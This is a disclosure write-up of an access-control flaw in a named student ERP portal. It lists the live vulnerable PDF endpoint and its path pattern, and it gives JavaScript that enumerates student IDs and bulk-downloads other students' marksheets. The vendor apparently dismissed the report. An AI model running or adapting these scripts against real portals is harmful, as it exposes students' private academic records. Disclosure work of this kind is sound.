---
id: Rajendra
order: 1
title: Responsible Disclosure: Critical IDOR Vulnerability in Ivy-Edu 5.0 ERP Student Portal
publishedDate: June 29, 2026
readTime: 6 min read
category: Responsible Disclosure
summary: This document details the discovery and responsible disclosure of a Critical Broken Access Control (IDOR) vulnerability found in the official student portal of RUB Student Portal.
---

# Responsible Disclosure: Critical IDOR Vulnerability in Ivy-Edu 5.0 ERP Student Portal

## Overview

This document details the discovery and responsible disclosure of a **Critical Broken Access Control (IDOR)** vulnerability found in the official student portal of [RUB Student Portal](https://rubstudent.ivyeduerp.com).

**Vulnerability Type**: Insecure Direct Object Reference (IDOR)  
**Severity**: Critical (CVSS 9.1)  
**Affected System**: Ivy-Edu 5.0 ERP  
**Discovered**: June 2026


## Vulnerability Summary

Any authenticated student can access and download **any other student's academic records** by simply modifying the student ID in the URL.

The core endpoint `pfdRes.aspx` does not perform proper authorization checks, allowing unauthorized data exfiltration.

## How I Discovered This Vulnerability
### 1. Initial Exploration
While logged in as a normal student (ID: xxxxx), I visited the marksheet page:

**URL**: `https://rubstudent.ivyeduerp.com/Portal_Student/MarkSheetall2.aspx`

In the page source, I noticed this iframe:

```html
<iframe src="pfdRes.aspx?fpath=~/Portal_Student/Reports/YEAR/Sem1/R/ID.pdf" ...></iframe>
```
This revealed the PDF serving mechanism.

### 2. Discovering Predictable Structure
I changed the student ID in the URL:

`https://rubstudent.ivyeduerp.com/pfdRes.aspx?fpath=~/Portal_Student/Reports/YEAR/Sem1/R/ID.pdf`

**Result**: It loaded another student's marksheet successfully.

### 3. Brute Force & Automation
I wrote a simple script to find more IDs:
```js
for(let i = xxx; i < xxxx; i++) {
  let url = `https://rubstudent.ivyeduerp.com/pfdRes.aspx?fpath=~/Portal_Student/Reports/2024/Sem1/R/${i}.pdf`;
  fetch(url, {credentials: 'include'}).then(r => {
    if(r.ok) console.log(`Found: ${i}`);
  });
}
```
**This confirmed hundreds of accessible student records.**

### 4. Discovering more endpoints
I changed the Year, sem, and exam type (R or B ) of student in the URL:

**YEAR :** `https://rubstudent.ivyeduerp.com/pfdRes.aspx?fpath=~/Portal_Student/Reports/{YEAR}/Sem/R/ID.pdf`

**SEM :** `https://rubstudent.ivyeduerp.com/pfdRes.aspx?fpath=~/Portal_Student/Reports/YEAR/{Sem}/R/ID.pdf`

**EXAM :** `https://rubstudent.ivyeduerp.com/pfdRes.aspx?fpath=~/Portal_Student/Reports/YEAR/Sem/{B}/ID.pdf`

**I write js code for validate all**
```js
for(let i = xxxxx; i < xxxxx; i++) { // for all vaild ID
  for(let j = xxxx; j < xxxx; j++) { // for all vaild years
    let url = `https://rubstudent.ivyeduerp.com/pfdRes.aspx?fpath=~/Portal_Student/Reports/{j}/Sem1/R/${i}.pdf`;
    fetch(url, {credentials: 'include'}).then(r => {
    if(r.ok) console.log(`Found: ${i}`);
  });
  }
}
```


### 5. Bulk Download Script
I wrote a js script for downloading all pdf 
```js
const baseUrl = "https://rubstudent.ivyeduerp.com";
const studentIds = [xxxxx, xxxxx, xxxxx /* add all found IDs */];

for (let id of studentIds) {
    let url = `${baseUrl}/pfdRes.aspx?fpath=~/Portal_Student/Reports/YEAR/Sem1/R/${id}.pdf`;
    fetch(url, {credentials: 'include'})
        .then(r => r.blob())
        .then(blob => {
            let a = document.createElement('a');
            a.href = URL.createObjectURL(blob);
            a.download = `2024_Sem1_${id}.pdf`;
            a.click();
        });
    await new Promise(r => setTimeout(r, 700));
}
```
### 6. Testing Other Modules
I tested related endpoints:

**Profile:** `/Portal_Student/ProfileNew_Coll.Aspx?id=xxxx`

**Migration:** `/Portal_Student/Migrartion.aspx?roll=xxxx`

**Receipt:** `/Portal_Student/subRegReceipt.aspx?roll=xxxx`

Result: While some modules had partial protection, the marksheet PDF endpoint remained fully open.
## Technical Details

### Vulnerable Endpoint
```http
GET https://rubstudent.ivyeduerp.com/pfdRes.aspx?fpath=~/Portal_Student/Reports/2024/Sem1/R/{student_id}.pdf 
```
### File Storage Pattern:
```text
~/Portal_Student/Reports/{Year}/{Semester}/R/{StudentID}.pdf
```

### Root Cause:

* Predictable numeric Student IDs
* No server-side ownership validation in pfdRes.aspx
* Reliance on "security by obscurity"
* Missing authorization logic in backend handlers (ivyEduPlogin.pfdRes.View() and Page_Load)

### Impact

* Any student can download all other students' marksheets.
* Full academic history of the institution can be exfiltrated.
* High risk of data leakage, fraud, and privacy violations.


### Vendor Response
I submitted a detailed report with full PoC on June 6 2026.

Vendor Reply: "We intentionally added this feature."

**My View: This is clearly not a feature. Allowing any student to download any other student's marksheet is a severe security flaw, not intended functionality.**

### Responsible Disclosure
```
Discovered: June 04, 2026
Report Submitted: June 6 2026
Vendor Response: Dismissed as "feature"
Public Disclosure: After reasonable time
```